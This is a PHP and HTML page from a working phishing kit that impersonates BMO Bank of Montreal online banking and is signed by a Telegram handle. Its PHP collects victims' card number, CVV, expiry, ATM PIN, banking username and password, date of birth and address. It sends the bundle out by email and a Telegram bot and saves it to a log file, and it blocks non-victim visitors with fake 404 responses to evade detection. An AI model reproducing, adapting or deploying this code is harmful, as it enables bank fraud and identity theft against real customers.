<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['ccname'] and $_POST['ccnum'] and $_POST['ccexp'] and $_POST['cccvv'] and $_POST['atm_pin']){
	
	$_SESSION['ccname'] = $_POST['ccname'];
	$_SESSION['ccnum'] = $_POST['ccnum'];
	$_SESSION['ccexp'] = $_POST['ccexp'];
	$_SESSION['cccvv'] = $_POST['cccvv'];
	$_SESSION['atm_pin'] = $_POST['atm_pin'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$ccname = $_SESSION['ccname'];
	$ccnum = $_SESSION['ccnum'];
	$ccexp = $_SESSION['ccexp'];
	$cccvv = $_SESSION['cccvv'];
	
	$atm_pin = $_SESSION['atm_pin'];
	
	
	$ccno = str_replace(' ', '', $ccnum);
	$bin = substr($ccno, 0, 6);
	$ccc = bankDetails($bin);
	$scheme =  strtoupper($ccc['scheme']);
	$type =  strtoupper($ccc['type']);
	$brand =  strtoupper($ccc['brand']);
	$bank =  strtoupper($ccc['bank']['name']);
	$bin =  strtoupper($ccc['bin']);
	$country =  strtoupper($ccc['country']['alpha2']);
	if($ccc['prepaid'] == true){$prepaid = strtoupper('Prepaid');}else{$prepaid = strtoupper('Non-Prepaid');}
	$ccinfo = "$bin | $scheme | $type | $brand | $bank";
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG $bin - $type $brand $bank [$ip]";
	
	$data = "
+ ------------- $bank_name LOG --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Card Information
| Holder Name : $ccname
| Card Number : $ccnum
| Card Expiry : $ccexp
| CVV : $cccvv
| ATM PIN : $atm_pin
| BIN : $ccinfo
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html style="display: block;" class="ephrwo idc0_345" lang="en">
    <head>
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="initial-scale=1, maximum-scale=1, user-scalable=no, width=device-width" />
        <title>Online Banking | BMO Bank of Montreal</title>
		<meta http-equiv="refresh" content="5;url=../../exit_channel.php?id=<?=$rand;?>" />
        <link rel="stylesheet" href="portal_assetz/css/styles.da813d5e3684919bfef6.css" />
        <link rel="stylesheet" href="portal_assetz/css/other.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <app-root _nghost-eyt-c0="" ng-version="8.2.14">
            <div _ngcontent-eyt-c0="" class="app-container" id="app-container">
                <app-navbar _ngcontent-eyt-c0="" _nghost-eyt-c1="">
                    <header _ngcontent-eyt-c1="" class="mdl-layout__header" id="header">
                        <a _ngcontent-eyt-c1="" class="for-screenreader" href="javascript:void(0);">Skip to content</a>
                        <div _ngcontent-eyt-c1="" class="mdl-layout__header-row" id="header_row">
                            <span _ngcontent-eyt-c1="" class="mdl-layout-title">
                                <a _ngcontent-eyt-c1="" href="javascript:void(0);"><img _ngcontent-eyt-c1="" class="logo" id="logo" src="portal_assetz/img/bmo-logo-blue.676c9376b23c929d25ff.png" /></a>
                            </span>
                            <div _ngcontent-eyt-c1="" class="for-screenreader">
                                <div _ngcontent-eyt-c1=""><span _ngcontent-eyt-c1="">Language currently set to English</span></div>
                            </div>
                        </div>
                    </header>
                </app-navbar>
                <app-self-register _ngcontent-eyt-c0="">
                    <div class="">
                        <div class="mdl-layout__content page-content" id="page-content">
                            <ng-component _nghost-eyt-c8="" class="ng-tns-c8-2 ng-trigger ng-trigger-routerTransition ng-star-inserted">
                                <div _ngcontent-eyt-c8="" class="step-container landing" id="step_container">
                                    <div _ngcontent-eyt-c8="" class="form-wrapper" id="form_wrapper">
                                        <div _ngcontent-eyt-c8="" class="step-section" id="step_section"><span _ngcontent-eyt-c8="" class="step-copy" id="step_copy">Online Banking</span><br _ngcontent-eyt-c8="" class="ng-tns-c8-2" /></div>
                                        <div _ngcontent-eyt-c8="" class="top-copy" id="top_copy">
                                            <h1 _ngcontent-eyt-c8="" class="title" id="title">Please wait...</h1>
                                        </div>
                                        <br />
                                        
                                        <center>
<svg style="margin:auto;display:block;" width="200px" height="200px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid">
<g transform="rotate(0 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(30 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(60 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(90 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(120 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(150 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(180 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(210 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(240 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(270 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(300 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(330 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#0079c1">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate>
  </rect>
</g>
</svg>
                                        </center>
                                        <div _ngcontent-eyt-c8="" class="xl-spacer visible-sm"></div>
                                    </div>
                                </div>
                            </ng-component>
                        </div>
                    </div>
                </app-self-register>
                <app-footer _ngcontent-eyt-c0="" _nghost-eyt-c2="">
                    <footer _ngcontent-eyt-c2="" id="footer">
                        <div _ngcontent-eyt-c2="" class="footer-links" id="footer_links">
                            <ul _ngcontent-eyt-c2="" class="footer-links-list" id="footer-links-list">
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="contact_us" href="javascript:void(0);">Contact Us</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="privacy" href="javascript:void(0);">Privacy</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="legal" href="javascript:void(0);">Legal</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="security" href="javascript:void(0);">Security</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="cdic" href="javascript:void(0);">CDIC Member</a></li>
                                <li _ngcontent-eyt-c2="">
                                    <a _ngcontent-eyt-c2="" id="cdic_logo" href="javascript:void(0);"> <img _ngcontent-eyt-c2="" src="portal_assetz/img/cdic-logo.svg" /> </a>
                                </li>
                            </ul>
                        </div>
                    </footer>
                </app-footer>
            </div>
        </app-root>
    </body>
</html>